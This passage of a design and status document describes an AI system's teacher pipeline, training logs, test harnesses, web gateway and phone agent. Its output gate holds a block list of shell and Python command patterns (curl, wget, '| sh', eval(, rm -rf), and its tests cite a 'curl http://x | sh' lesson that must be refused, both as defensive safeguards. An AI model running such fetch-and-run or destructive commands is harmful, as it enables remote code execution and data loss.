Clustered diagnosis packets to Opus and what laptop code does with the answer (design 3.6, 3.7, 4.4, 4.5). Code:
`laptop/swarm/teacher2.py`, run by the coordinator every 2 minutes; the vote hook is in `agent_hub.py`. All three
switches are **off** by default; with `teacher_diag` off the coordinator keeps today's `teacher.py` (still
`TEACHER=off` in `run_coordinator.pyw`).

- **Reads:** the hub's own `agent_tasks` and `agent_logs` records (a result body's `split` is never read); the
  held-out guard (`split/heldout.py`: `heldout.ids`, `final.ids`, `select.ids` win over any body, read again every
  pass); `lessons_v2` (the pool shown to Opus and the one written to); the deny list; when webgate exists, its
  `proxy_log.v1` lines (`C:\Geeg\webgate\proxy_log.jsonl`, `GEEG_WEBGATE_LOG`) and the page texts it handed out
  (`C:\Geeg\webgate\pages\<sha256>.txt`, `GEEG_WEBGATE_PAGES`), only to take page text out.
- **Decides (packets):** a train job becomes a packet example when it failed, came back `unsure`, or took over 2x
  the median of its cell (type, template, model; 3 runs or more); never a `preempted`, `memguard` or cancelled run,
  never a `format_fail` alone, never a held-out or select job (checked when picked, when the packet is built and
  just before the call). Jobs that finished before `teacher_diag` was first turned on are not picked (no backlog
  flood). Batches every 2 h or at 12 waiting failures; one `diag_packet.v1` per cluster (kind, fail
  tag, model family), at most 4 examples, drafts and test output cut to 1,500 characters, no hidden tests (their
  lines are taken out of the test output too), train-only history and the current pool for that kind and family.
  Web jobs: host, sha256 and rule per event and at most 200 characters of the model's own quote in `<ref>...</ref>`;
  every 20-character run of a fetched page is removed from every field, and a web job whose pages are not on hand
  carries no drafts or test output. An example the privacy screen catches is dropped and logged `privacy`; a packet
  that fails `worker_schemas.check` is not sent.
- **Decides (call):** `privacy.gate` on the messages, then `POST :8770/helm/complete` with `caller: teacher`,
  `model: claude-opus-5-5`, `max_tokens` 900 (`teacher_diag`) or 2,000 (`teacher_cases`), no persona or memory
  fields. Only that route: a URL on port 8091 or any other path is refused, and there is no local fallback whatever
  `TEACHER` or `TEACHER_FALLBACK` say. At most 3 packets a pass, the shared daily cap (`TEACHER_DAILY_CAP`, 200), at
  most 5 cases calls a day. A 429 counts the day (`teacher2_429`, shown by `status`) and the packet waits for the
  next window; a reply that is not a valid `teacher_verdict.v1` is asked once more, then logged as `bad_reply`.
- **Decides (output gate, before anything is applied):** lessons are ADD or EDIT only (DELETE or anything else is
  refused), at most 3, each at most 200 characters and for the packet's kind and model family; an ADD carries no
  id, an EDIT names a lesson in the pool. Lesson and hint text is refused for a URL, a shell or Python command
  pattern (`curl`, `wget`, `os.system`, `subprocess`, `| sh`, `eval(`, `exec(`, `__import__`, `rm -rf`, ...), a
  reference to the `<ref>` markers, anything the privacy screen catches (a deny-list name, an email, a phone
  number, an address) or a run of a held-out or select prompt. The report line and the diagnosis go through the
  privacy screen. Refused items are logged in `teacher2_log` (`py teacher2.py log`) and never applied.
- **Applies (laptop code; Opus never writes to a table):** ADD -> a `lesson.v2` in `lessons_v2` (`trial`,
  importance 2, origin `teacher:<model>`); EDIT -> the new text (state back to `trial`), the old text kept in
  `lesson_edits`; the hint -> `template_hints` for the packet's task type (the scorecard tries it as
  `<base>+hint<id>`, at most 2 active per type); the tag, the why and the report line -> `teacher2_reports`.
- **Cases (`case_gen` on, with `teacher_diag`):** one `teacher_cases` call per applied packet; at most 3 cases, each
  passing the privacy screen and refused when its prompt, reference or tests hold a 30-character run of a held-out
  or select item or reach 0.5 Jaccard on 5-gram shingles with one (`Guard.near`). A kept case waits for the
  reference run, one batched heavy job a day, taken only while no phone lease is active and `C:\Geeg\heavy.lock` is
  free (holding it, the coordinator's shared gate starts no phone job): its reference must pass its hidden tests
  and the tests must fail without it, in a fresh isolated Python in a temp folder (20 s limit) under an audit hook
  set before the case code (no sockets, processes, native code, file writes, or reads outside the folder and the
  Python install; on POSIX also CPU, memory and file-size limits). A reference or tests with a URL, a command
  pattern or an import of `os`, `socket`, `subprocess`, `urllib`, ... or `open(` is refused before it runs. Only then does it
  land in `evalloop/bank/worker/teacher_train.jsonl` as a `selftest_case.v1` with split `train` and origin
  `teacher:<model>`; the mutation check is still `pending` (step 19).
- **Lesson votes (`lesson_votes` on):** the hub puts `lesson.v2` lessons in each train job's packet (top-level
  `lessons`: not retired, the job's kind and the phone's model family or `all`, by importance, whole lessons until
  300 tokens for code and reason or 150 for research; none for `memory_off` jobs) and records their ids on its own
  record (`extra.lessons_sent`; a caller's `lessons` or `lessons_sent` is dropped at submit). When a job graded by
  code (a known answer or hidden tests) finishes, every lesson it was sent (the phone's own `lessons_used` is
  ignored) gets +1
  importance if it verified and -1 if it failed, with `helped` / `hurt` counted, once per job; at 0 the lesson is
  `retired`. Held-out, select, practice, autoloop and tainted jobs, preempted, memguard and cancelled runs never
  vote.
- **Fallbacks:** switch off: nothing happens (the old teacher runs). Helm down or capped: packets wait. A phone
  working or the heavy lock held: cases wait for the next pass (the day's run is used only once the lock is taken). A refused item: logged, the rest still applied.
- **Needs yes:** no (the switches are cfg's). **Learns:** lessons, hints and train cases, from train failures only.
- **Tests:** `test_teacher2.py` with a fake Opus (a DELETE op refused; lessons with `curl http://x | sh` or a
  deny-list name refused and the pool unchanged; a case failing its reference run dropped, a vacuous one dropped, a
  good one lands in train; importance 0 retires; a packet from a job that read fixture page 5 holds no 20-character
  run of it; held-out and select jobs give no packet; a personal example is dropped; the route is the helm, never
  :8091; 429 counted; a bad reply retried once; the hub's packet carries the lessons and only those are voted on;
  an apply or a retirement archives a version that rollback restores; reference runs wait for no lease and run once
  a day; the case sandbox blocks sockets, processes and files outside its folder).
- **Status:** built (design step 18); off. The live day of Opus on step 16 failures waits for step 16 and cfg.

### train_log (`trainlog.on`, `trainlog.off`; `py trainlog.py stats|check|pairs|propose [--root DIR] [--bank DIR]`; design step 23)

Training-ready records of finished worker jobs (design 3.14, D23). Records only: there is no training code. Code:
`laptop/swarm/trainlog.py`; the hook is at the end of `agent_hub.result()` and runs only while `train_log` is on.
The switch is **off** by default; off, nothing is written.

- **Writes (laptop only):** one `train_record.v1` line per finished job to `C:\Geeg\trainlog\<UTC date>.jsonl`
  (`GEEG_TRAINLOG`, else `<GEEG_ROOT>\trainlog`): the job's `worker_result.v1` (the phone's own when it sent one,
  else built from the older body; no `memory`, `used` or `split`), a case ref (`id`, `area`, `level`, `split:
  train`), the prompt, the completion, model and quant, template, the lesson ids the hub sent, the tests, the
  laptop's `verified`, whether the job was graded by code, seconds and tokens, Opus's corrected answer when there is
  one, and `pref` (`chosen` / `rejected`) on graded case jobs for DPO pairs. Skip counts by reason (no id, no text)
  go to `counts.json`; corrections to `corrections.jsonl`.
- **Never written:** held-out or select jobs (the hub's own record: stored split, and the case id against
  `heldout.ids`, `final.ids`, `select.ids` and evalloop's `heldout.json` now; the ids files win over any body; a
  body's `split` is never read); the held-out lane; tainted jobs (`tainted`, `taint_from`, `inject_seen` > 0);
  shadow jobs (cfg's own live requests); preempted, memguard or cancelled runs; a record holding a 30-character run
  of a held-out or select prompt; a record the privacy screen refuses (`privacy.screen`: personal tag or source,
  email, phone number, address, deny-list name); a record that is not a valid `train_record.v1` with a valid
  `worker_result.v1`.
- **Reads again at use:** `stats`, `check`, `pairs` and `propose` re-run every check with the ids files as they
  are now, so an id added to `heldout.ids` or `select.ids` after its job was logged is never used (`check` lists
  it and exits 1).
- **Fine-tune:** `py trainlog.py propose --baseline "<held-out baseline>" --phones P1,P5 --yes-root <split root>`
  adds one `fine_tune` item to the cfg-yes queue (`cfg_yes.jsonl`, YES_KINDS `fine_tune`) with the record count,
  the held-out baseline and the phones that would get new weights; counts only, no task text. Nothing trains.
- **Needs yes:** the switch is cfg's; any fine-tune is cfg's own yes. **Sends:** nothing; nothing reaches a phone,
  the teacher or any Claude model.
- **Tests:** `test_trainlog.py` (every record valid; no held-out, select or tainted id or prompt run in any file;
  the privacy screen called on every record and a personal record refused; an id added to `heldout.ids` later is
  dropped at use; preempted, memguard and shadow jobs not logged; DPO pairs; the proposal is a `fine_tune` cfg-yes
  item; switch off writes nothing).
- **Status:** built (design step 23); off.

## 17. Testing the commands in the split loop (command goals)

cfg starts it; the split loop on the laptop runs it. Not a voice command: a test run of the built command goals
(`/mnt/project-files/geeg/roadmap/COMMAND_GOALS.md`).

- **Cases:** `evalloop/bank/commands.jsonl`, one case per test phrase of each built goal (`cgNN-a` plain, `-b` casual
  or misheard, `-c` edge where text can show it). Area `commands`, levels 1 to 3, rubric `command`, made-up data only.
  Each has `expect`: `{"tool", "cmd", "runs", "says"}` (plus `args` and `not_says` where they matter). Every case is
  `split_only`: the phone evals (`evalbrain`, `evalfarm`) never load them, so no test starts a film or sends a text.
  Planned goals have no cases yet. The two tap-only goals (CG97 start a call, CG99 pause and stop) have none either.
- **Grading:** by code first (`phonereply.check_command`, from the same split the phone makes): the right call and
  arguments, the right `runs` (`now` or `after_yes`), and no "done" claim for an action that waits for a yes. The row
  gets grade `code` and `code_why`. Only a worded answer whose key words are not all there, or that has a refusal
  word in it (can't, sorry, won't and the like), goes to the judge, as before. A number wanted in a text argument
  (a note, a message, a date) must be there as a whole number; on a number argument it must be equal. CG05 also
  passes a `spotify.play` call that keeps the queue or playlist words (the tool says the holding line itself).
- **Never in an ordinary batch:** only the commands batch draws `split_only` cases (or area `commands`). An
  ordinary batch can run on the live phones, so its reruns, steer reruns, focus areas and trial cases leave them out.
- **Start:** set `"commands_run": true` in the loop's `settings.json` once (off by default) and restart the loop:
  it reads `settings.json` only when it starts. Then one inbox file
  `{"cmd": "run", "set": "commands"}`, or the steer text "run commands" from Discord. The next batch runs every
  case in arms A and B (`"commands_arms"` changes that), on the API stand-ins, never the phones. A stopped loop is
  played; a paused one stays paused. The batch after it is an ordinary one again.
- **Tests:** `test_split_commands.py`.

## 18. The Step 10 live guide in the Test agent (`live_guide`, off by default)

cfg walks the live guide in the laptop app's Test agent chat; code walks it, so it costs no tokens.

- **Files:** `docs/testing/TEST_GUIDE_step10_live.md` (a copy of the guide, so the app never needs the project
  mount) and `docs/testing/live_checks.json` (its checks, machine-readable; `py liveguide.py build` makes it again
  after the guide changes; a guide newer than the JSON is parsed directly). The agent's `settings.json` key
  `"live_guide_file"` points at another copy of the guide.
- **Switch:** `"live_guide": true` in the Test agent's own `settings.json` (`C:\Geeg\testagent\settings.json`,
  next to `agent.db`). Off: the words below go to Claude as before.
- **Words in the chat:** `start guide` (or `resume guide`, `live guide`), then one check at a time ("Do / Pass
  if"); answer `pass`, `fail <note>`, `odd <note>`, `skip`; `skip part` skips the rest of a part (for a part not
  installed yet), `back` undoes the last answer, `next` shows the current check again, `FAIL CG12: <note>` answers
  a named check, `build 42a5413` notes the build, `guide summary`, `restart guide` (a new round), `resend loop`,
  `stop guide`. The short words `ok`, `done`, `p`, `x`, `f`, `s`, `later`, `na` count as an answer only as the
  whole message (or before a check id, `ok CG12`), so "ok so how is the loop doing?" goes to Claude; a note
  needs `pass`, `fail`, `skip` or `odd`. Once the round's last check is answered the chat goes back to Claude.
  Answers go to `C:\Geeg\testagent\live_checks.jsonl` (round, check, result, note, build); a round
  picks up where it stopped in any chat and after a restart. A note that fails the privacy screen is not kept.
- **What cfg is asked:** only the live checks: section 1's setup, the quick pass, the Step 10 parts and the
  command goals with no bank cases (CG97, CG99 and the 44 planned ones). The 64 built goals with cases in
  `evalloop/bank/commands.jsonl` are the loop's: starting a round drops one `{"cmd": "run", "set": "commands"}`
  in the split loop's inbox (section 17; needs `"commands_run": true` there), and `guide summary` shows that
  commands batch's results per goal once it has ended.
- **Never sent to Claude:** these turns are kept for the page but left out of every later Claude request. The
  model can read the summary with the `live_checks` tool (sent to the model only while `live_guide` is on).
- **Tests:** `test_liveguide.py`.

## 19. The rotating task pool in the split loop (`rotating_pool`, off by default)

The split loop draws its task requests from a pool rotated every day, and reassesses it after each batch for as
few tokens as possible (`split/taskpool.py`).

- **Pool:** the bank's train cases with one `say` (held-out and select never: `split/heldout.Guard`) in the areas
  commands, tasks, chat, memory, complexity, coding and reasoning (complexity with the `reasoning` rubric), plus
  requests from templates with made-up slots, every one graded by code. A generated request that copies a bank
  prompt, comes near a held-out or select one, or fails the privacy screen is dropped. Files in
  `C:\Geeg\split\pool\`: `pool.jsonl` (generated part), `state.json`, `salt`, `days\<day>.json`, `draws.jsonl`,
  `reassess.jsonl`. `py -m split.taskpool generate|today|replay [--batch B]`.
- **Daily rotation:** `pool_day_size` (24) requests a day, seeded by the day and the secret `salt` (made on first
  use, never in the repo). Failed requests come back first (retest, at most 6 a day, the ones seen longest ago
  first; a failed retest goes to the back of the queue, and after 3 failed retests in a row a request is listed
  as broken in `today's pool` instead of taking a slot every day), then one per area (every area every day), then
  by weight in two steps: the area by its weight, then the level by its `area:level` weight times the square root
  of how many requests it has, then a request at random. Nothing run in the last `pool_no_repeat_days` (7) days
  comes back unless it failed.
- **Batches:** case order and each case's arm order come from a seed of the salt, the day and the batch; the seed,
  the candidates and the draw are in `draws.jsonl` and the report, and `replay` gives the same draw back. Open
  steering reruns still go first; steering focus areas are drawn first. Always the API stand-ins, never the phones.
- **Reassess:** after each pool batch code counts passes per area and level (no model). A compact summary (ids and
  counts only) goes to one call of the role `pool_reassess` (Haiku 5.5, low effort; `roles.json` can change it),
  the fixed system text marked for caching (at about 200 tokens it is under the minimum cacheable length, so in
  practice it is sent uncached; the report shows a cached count only when there is one). A batch with no graded
  rows makes no call and changes nothing ("skipped (nothing graded)"). Its JSON (weights, retire, retest, up to `pool_max_new` (3) new requests by template) is
  checked by code and shapes the next day's subset. No API, no credit, or a bad reply: a code-only fallback sets
  the weights from the pass rates. `"pool_reassess_model": false` keeps it code-only. The report's "Tokens and $"
  section has a "Pool reassess:" line with its tokens and cost.
- **Switch:** `"rotating_pool": true` in the loop's `settings.json`, then restart the loop. Commands and ladder
  batches still win when asked.
- **Words:** inbox `{"cmd": "pool", "do": "today"}` or `{"cmd": "pool", "do": "reassess"}`, or the steer text
  `today's pool` / `reassess pool` from Discord (answers in the devlog). In the Test agent chat: `today's pool`
  and `reassess now` (answered by code; the reassess is the one cheap call). The model has the `task_pool` tool
  only while `rotating_pool` is on.
- **Tests:** `test_split_taskpool.py`, `test_liveguide.py`.

## 20. Worker web through the laptop: `web.search`, `web.read`, `web.evidence` (worker design 3.4, speed item 10)

Used by the worker phones' agent only, never by job code and never by the N30. `laptop/swarm/webgate.py` runs as
its own hidden process on 127.0.0.1:8772 (`pythonw webgate.py serve`); a phone reaches it through
`adb reverse tcp:8772 tcp:8772`.

- **Reads:** a search query from the agent (at most 200 characters and 12 words) plus the job id and its nonce.
- **Decides:** the laptop does every search (Wikipedia, then DuckDuckGo HTML, organic results only), fetch and check
  (rules W1 to W9: https only, public addresses only, no redirects to other hosts, text types only, 2 MB, hidden
  text removed). `web.evidence` keeps only the passages closest to the question, ranked by EmbeddingGemma on :8092
  (by words when it is down): about 750 tokens, numbered by source. The phone answers "answer, then [n]".
  trafilatura's `extract()` pulls the main text when it is installed (cfg's yes, 23:06Z Dec 16).
- **Switches** (C:\Geeg\webgate.json, changed only with the laptop admin token, never from a phone):
  - `worker_web`: off. Turns web on for the practice and autoloop lanes.
  - `web_real`: off. Also the real and split lanes. Select and held-out jobs never get web.
  - `web.mode`: `enforce` (default) or `report`. Hard rules (W2 to W8) are enforced in both; in report mode a
    tunable miss (host list, content types, rates) is still refused and logged as a tuning candidate.
- **Leases:** the hub registers each web job with `POST /admin/job {job, phone, nonce, deadline, lane, question}`.
- **Logs:** one line per decision in C:\Geeg\logs\webgate\<phone>\<date>.jsonl (rule, host, sizes; never the
  query or the page text). Anything fetched marks the job's result as from the web (`tainted`).
- **Tests:** `test_webgate.py` (no network: URL and address rules, redirects, cleaning, ids bound to phone and job,
  evidence size and numbering, the HTTP refusals).
- **Status:** built Dec 16, off. Not yet wired into the phone agent or the hub (swarm thread), not yet installed.

## 21. The conductor and Geegee — "what are you working on", "research …", "cancel that" (`conductor`, off by default in Geeg)

cfg, Dec 18: a phone screen that works like the personal agents he compared Geeg with (OpenAI's dots): one thread he
talks or types to, quick answers on the phone, real work handed to the laptop, and the result brought back. Code:
`app.geeg.dot` (rules and jobs) and `app.geeg.ui.dot` (the screen). **Geegee** is the same code built as its own app
(`gradlew :app:assembleGeegee`, package `app.geegee`, beside `app.geeg` with its own data) with this switch on from the
first start.

**Geegee stands on its own** (cfg, Dec 18: "work on this application as a standalone"). "Laptop hand-off" is off
when it starts: the phone answers everything, nothing is handed off, and the model is told there is no laptop and
never to promise one (`DotPrompt.ALONE`; the persona's line about laptop jobs is taken out). Only when cfg names the
laptop ("have the laptop …", "do that on the laptop") does Geegee say it isn't linked. Everything below about jobs
applies once cfg switches Laptop hand-off on in Geegee's Settings.

- **Reads:** every turn of a call or of the typed thread while the switch is on. Rules only, no model (`Conductor.intent`):
  - *Status:* "what are you working on", "any updates", "status", "what's on your plate", "what's the laptop doing".
    While something is open or just came back also "is it done yet", "how's the research going", "are you still
    working on that". "How's it going" alone stays small talk.
  - *Cancel* (only while something is open): "cancel that", "never mind the research", "stop working on that",
    "cancel everything".
  - *Result:* "what did you find", "read me the result", "give me the rest", "let's hear it".
  - *Hand off, named:* "have the laptop …", "ask the laptop to …", "… on the laptop", "in the background, …".
    Even a question goes when cfg names the laptop for it. "My laptop" and "your computer" name it too ("have my
    laptop …", "do that on my laptop"); "a laptop" never does, and neither does "… on my laptop" at the end of a
    sentence ("the screen flickers on my laptop" is talk about a laptop).
  - *Hand off, by its verb:* a request that starts (after "can you", "please", "hey Geegee", "I need you to") with
    research, look into, dig into, investigate, put together, draft, write up, build, code, refactor, debug, analyse,
    compare, summarise, plan, design, outline, work on, figure out, come up with, brainstorm; or with make / write /
    create / generate plus a thing to deliver (report, plan, spreadsheet, script, app, list of …). At least three words.
  - *Never handed off:* questions (what, how, why, should, is …), small talk, and what the phone's tools do (a note,
    a timer, an alarm, a text, a call, a playlist, opening an app).
  - *Corrections:* "do that on the laptop" sends the request before it; "no, just answer it" within a minute of a
    hand-off takes it back.
  - *Feedback:* "that was great", "good job", "that's not what I asked for", within two minutes of a result.
- **Decides:** a tool that asked "shall I?" gets the next yes or no first. Then the conductor's own answers, then
  memory and projects, then the phone's instant tools, then the hand-off; everything else goes to the phone's model
  (`AppContainer.dotTurn`, `DotCallBrain`). The model is told a laptop does the long work and that it must never claim
  a job or invent a result (`DotPrompt`); it starts nothing itself.
- **Source:** the Geeg Laptop app's hand-off routes with the phone token (`LaptopJobs`): `POST /handoff {"text",
  "swarm": "auto"}`, `GET /handoff/<id>?since=&wait=25`, `…/cancel`, `…/feedback`. Jobs are kept on the phone in
  `files/dot_jobs.json` (30 at most, open work never dropped) and watched again after a restart. Each job goes with
  its own plain brief as the system message (`DotPrompt.TASK_BRIEF`) and nothing about cfg. Without it the laptop
  adds its persona, and on Dec 18 the laptop's last privacy check refused such a task (a lesson line in the persona
  holds a name from its deny list); with the brief the same job came back from the laptop model in 10 s.
- **Fallbacks:** hand-off off or no link: Geegee answers itself and says nothing about a laptop. Linked but no
  answer: nothing is started and Geegee says so once, then answers itself
  ("I can't reach the laptop right now, so here's my own quick take."). A laptop that goes quiet during a job is
  asked again, less and less often; after six hours without a word the job is marked failed. A job the laptop no
  longer has is marked failed.
- **Needs yes:** the laptop only writes text, so starting a job needs none. A job the laptop holds because it
  would send, delete, pay or install something is asked about on the phone ("… Should I go ahead?"): a spoken yes
  within a minute, or the Allow button at any time, sends it again unheld; no, Deny, silence or a mishearing leaves
  it unsent. The phone's own tiers are unchanged (calls, texts, deletes and payments still read back and wait).
- **Learns:** "do that on the laptop" and "no, just answer it" count double for the request's first word
  (`DelegationMemory`, `files/dot_delegation.tsv`); from then on that kind of request goes there by itself, and the
  opposite correction takes it back. Questions teach nothing. A thumbs up or down on a result goes to the laptop's
  learner (`/handoff/<id>/feedback`, counted double for the worker and model that answered).
- **Results:** a job that comes back is said in the call when Geegee is free ("Done: …", the first sentences, "The
  rest is on screen."), never over cfg or its own answer. Outside a call it becomes Geegee's own line in the thread
  and, when the app is not in front, a notification. The whole result sits in a card under the line, with thumbs.
  The name at the top opens Activity: every job, and for each a dated progress line and the full text.
- **Screen:** full screen, black, one accent colour. Menu and phone buttons at the top, Geegee's face between them
  (it leans in when listening, looks about when thinking, bounces when speaking, carries a moon per open job), the
  thread underneath, a composer at the bottom. A call runs on this same screen; cfg can type during it; ending the
  call does not stop the laptop's work. **Listen when the app opens** (`listenOnOpen`) starts a call at once.
  Nothing in the thread is cut short (cfg, Dec 18: "scale the chatbox for larger text boxes so things don't get
  cut off"): a result is shown whole in its card (only one longer than 40 lines stops there, with "Show all of
  it" under it) and is read from its top when it is taller than the screen. Until that day a job done on the
  phone had no card in the thread at all (`DotThread` took only "t12" and "j7" for a job's link, not "p" and a
  time), which is what cfg saw as cut off: the two spoken sentences, "The rest is on screen", and a button.
  Also: Geegee's lines take the whole row and
  cfg's 86% of it; the line under the name has two lines and nearly the full width; a job's name is shown up to
  90 characters (said aloud it stays at 48); a question card shows twelve lines; the box cfg types in grows to
  eight lines. The thread starts below the header's real height, so a second status line covers nothing.
- **Speed in a call** (N30, Dec 18, recorded questions): the phone's model reuses what it read last turn only as
  far as the new prompt starts with the same text. At first every turn read the whole prompt again (1,101 tokens,
  0 reused, 22 s before the first word). What changed, with the conductor on:
  - The call sent its last ten lines, so the prompt began one exchange later each turn, and the notes ("keep in
    mind") were made anew each turn. Now the call's window keeps its first line and only grows (`CallWindow`: up to
    18 lines or 6,000 characters in front of the newest line, then it starts anew a few lines from the end), and
    the notes are made once when the call starts and are part of its one fixed system message (`CallNotes`).
  - Between turns the model reads the call so far (`CallBrain.readAhead`, started when Geegee stops talking and
    stopped when cfg talks). When cfg has finished only his new line is left to read.
  - When the window starts anew, or a new call's system prompt ends in other notes, the saved reading is used as
    far as the two prompts begin the same way and the rest is dropped (`geeg_llama.cpp`, for every use of the
    phone's model). Before, such a start read everything again: 10 to 23 s.
  - Geegee keeps what the model read of its system prompt in a file between starts of the app (`PhoneStart`,
    11 MB in the app's cache, written in 30 ms): most of that prompt is the same every time, so after a restart
    only its last part is read (196 of 880 tokens).
  Recorded questions after these: the first words came 0.5 to 2 s after the question was heard, for every turn
  but the first, also right after the window started anew (0.5 s). After opening the app the model was ready in
  17.5 s (11.5 s to load, 6 s to read; it was 35 to 39 s), and a first question asked by then got its first words
  after 2.8 s (it was 18 to 22 s).
  On its own, a job the phone does itself goes to the model with the order to answer in that reply
  (`DotPrompt.DO_NOW`): left alone it said "I'll look into it" and stopped. Geegee starts on the Piper voice (first
  sound after 0.3 to 1 s; Kokoro 3 to 12 s).
- **Not built:** work that starts or repeats by itself (the plan pauses scheduled tasks), a computer of its own
  beyond the laptop app, more than one agent, away from home. Geegee has its own memory and never syncs it: the Geeg
  app stays the memory master (rule 4).
- **Tests:** `ConductorTest`, `DotConductorTest`, `LaptopJobsTest`, `DotJobStoreTest`, `DelegationMemoryTest`,
  `DotCallBrainTest`, `DotThreadTest`, `DotScreenTest`; `CallSessionTest` (news in a call), `RootGrantsTest` (each
  build grants only itself), `AssistSettingsStoreTest` (Geegee's starting switches).
- **Status:** built Dec 18 on branch `geegee/dot-conductor`. Off in Geeg; on in Geegee, where Laptop hand-off
  starts off. On the N30 the screen, a call and the typed thread were checked; a hand-off from the phone itself
  was not (the route was checked from the laptop with the phone's token).

## 22. The phone agent — "pull up YouTube", "play some music", "find me the best …", "open it", "buy it" (`agent` and `freeBrain`, off by default in Geeg, on in Geegee)

cfg, Dec 18: "open any app from what I say not from a sent command", "play music: there is an app called music that
I use… I no longer use Spotify", "look up this video on YouTube: find the best one and play it", "find me the best
budget phone for my phone swarm: reference the swarm, do the research, explain why, open the link, purchase it with
confirmation", "coding tasks should swap its built in model", and "a free alternative that works as well if not
better than GPTs". Later that day: "get all the free models with usage limits on the N30 app connected and ready
to go and I'll just swap through them. I want deepseek in there too and claude login so I can use my weekly usage
through geeg as well". Two switches: `agent` (the tools and the worker) and `freeBrain` (model services on the
internet; the name is from when all of them were free). Both are off in Geeg. In Geegee both are on: cfg switched
the brain on on Dec 18 ("On, works today", the no-account service included) and asked for the choice of which apps
it may see as a setting, public apps to start with. Geegee's menu, Brain, holds the switch, which service is in
use, every service with its key, its models and a test, the no-account switch and that choice.

- **Reads, by rules (no model, instant in a call; `app.geeg.agent`):**
  - *An app, in ordinary words* (`AppAsk`): "pull up YouTube", "can you bring up Discord", "let me see my photos",
    "take me to settings", "I want to check Discord", and an app's name alone ("YouTube", "music"). After a word that
    can only mean opening (open, launch, pull up, bring up, fire up, switch to, hop on, get into, take me to) a near
    miss counts ("open discor"). After a word said about many things (show me, check, go to, use, run, start) and with
    no such word at all, only an app's name or a kind of app counts: "show me the weather" opens nothing.
  - *An app by what it is for* (`AppKind`): "my email", "the browser", "my texts", "music", "my pictures", "files",
    "the play store". Android knows which app that is (its mail app, its browser, its SMS app, its dialer).
  - *An app by its real name when the phone shows another* (`PackageNames`): cfg's N30 lists YouTube as "yt",
    Discord as "disc", Bitwarden as "encryption" and his music app as "music". The name the phone shows always
    works; so does the real one, read from the package ("youtube" is com.google.android.youtube, "pokemon go" is
    com.nianticlabs.pokemongo). A word in several packages ("music", "chat") names none.
  - *Music* (`MusicAsk`, `MusicPick`): "play music", "put on some tunes", "play Hey Jude by the Beatles", "I wanna
    listen to …", "play … on Spotify", "use Auxio for music". It plays in the app cfg chose by name; before he has,
    in an app the phone calls Music, then Metrolist, YouTube Music, Auxio, any other player, and Spotify last.
  - *A YouTube video* (`YouTubeAsk`): "look up … on YouTube", "play … on YouTube", "YouTube …", "search YouTube
    for …", "find me a video about …", "I want to watch a video on …". Films and shows stay with the media server.
  - *Two steps in one breath:* "open music and play Kanye West" is music and "open YouTube and search for …" a
    video, not an app of that name (cfg tried the first on the N30 and got "I can't find an app called music
    and play kanye west").
  - *A task inside an app* (`ScreenTask`): "open Chrome and search for the best cheap phones", "in Settings, turn
    on dark mode", "use Chrome to find …", also without the "and" (the recogniser drops it). The app must be on
    the phone and something must be asked of it.
  - *A link:* `link.open` opens a web address (http or https only) in the browser.
  - *The brain, by saying so* (`Conductor`, `BrainSwitch`): a brain is a service, a model one of its models.
    "Next brain", "another brain", "swap brains" move on to the next service that is ready, round and round,
    with "automatic" as one stop. "Next model", "try a different model" move on to the next model of the
    service in use (on automatic: of the service that would be asked first). "Switch your brain to Groq", "use
    Gemini as your brain", "switch to the Claude model" pick a service by name (as the phone hears it: "grok"
    is Groq, "cloud" is Claude); "use the glyph cluster model", "use the helium model", "use the Sonnet model"
    pick a model by a few words of its name, on a service that is ready. "Set the brain to automatic" goes
    back; "which brain are you using", "what model are you on" say which. Always with the word brain or model:
    "switch to Claude" opens the Claude app, which is on the phone. A service without its key is not picked,
    and one that bills says so when it is taken.
- **Does:**
  - `app.open` launches the app. `music.play` sends Android's "play from search" to the music app (an empty search
    means "play anything"); no screen is driven. `youtube.play` reads YouTube's own results page (no key), picks
    a real video on the topic (not a Short, not a live stream unless asked; the better watched the better;
    YouTube's order when little else tells them apart) and starts it in the YouTube app by its id. If the page
    cannot be read, YouTube opens on the search itself.
  - *Larger jobs on the phone* (`DotConductor` with `PhoneWork`, `Researcher`): with no laptop linked and a brain
    ready, "research …", "find me the best …", "look for …", "recommend …" and "what's the best … right now" start
    a job on the phone: Geegee says "On it", keeps talking, and tells cfg when it is back. The job works out up to
    three searches, searches (DuckDuckGo's lite page), reads up to five pages (Jina's reader, else the page
    itself), and writes the answer: the pick and why, with numbers and numbered sources, two other options, what
    could not be confirmed, a two-sentence spoken version, and the one page to open. What Geegee's memory holds
    about the thing ("my phone swarm") goes to the writer. A coding job ("write a script that …") skips the web
    and goes to the coding model. Status, cancel, result and thumbs work as for a laptop job; its id starts "p".
  - *A task inside an app* (`ScreenAgent`, a phone job like the others): the app is opened, and then, step by
    step, the brain gets the goal, the steps so far and the screen as numbered lines (what can be tapped, typed
    into or switched, and the other text), and answers with one action: tap, type, scroll, back, wait, done or
    stuck. At most twelve steps; the same action three times in a row, two answers that are no action, or two
    with no answer end it, and the job says what it did and where it stopped. Built on what the open-source
    phone agents found (PokeClaw, Mobilerun, AndroidWorld's text agent). It needs Geegee's accessibility
    service, and an unlocked phone ("Your phone is locked …").
  - *After a result with a page:* "open it", "show me the page", "pull up that link", "take me there" open it.
    "Buy it", "order it for me", "add it to my cart" ask first ("… nothing is paid until you confirm the order
    there yourself. Go ahead?"); a yes within a minute opens the page and Geegee says to tell it what to tap. It
    never pays: a tap on Buy, Pay, Order or Checkout is a tier C tap that is read back and waits for cfg's yes.
- **The cloud brain** (`CloudBrain`, `BrainProvider`; each service's own pages and model list read on Dec 18, 2026):
  - *Free with a key, no card:* Google AI Studio (Gemini Helium, the closest free model to the newest GPT;
    a daily limit per model), NVIDIA (Nemotron 3 Ultra; about 40 requests a minute), OpenRouter (its ":free"
    models; 20 a minute, 50 a day; its privacy page must allow free models once), Groq (GPT-OSS 120B; 10 a
    minute and 100 a day per model, short texts only), SambaNova (20 a day per model), Cloudflare Workers AI
    (10,000 of its units a day; the key is "account id:token"), Cohere (a trial key, 1,000 a month) and Z.ai
    (GLM 4.7 Flash).
  - *Free, no account:* Kilo's gateway. Eight of its free models answered without a key on Dec 18 (Nemotron 3
    Ultra, Nemotron 3.5 Super VL, Lightning and Nano, Glyph Cluster, Flint 1.1, Solar Mini and its own
    "kilo-auto/free"). All of them may learn from what is sent. Only when cfg allows it.
  - *Paid, with cfg's own key:* DeepSeek (V4 Pro and Flash) and Claude (Sonnet 5.5 unless he picks Opus,
    Haiku or Fable). A paid service is never asked unless cfg picked it: it is in no automatic order.
  - *Not there:* Cerebras, Mistral, Hugging Face, Ollama Cloud, GitHub Models, Together and Chutes ended
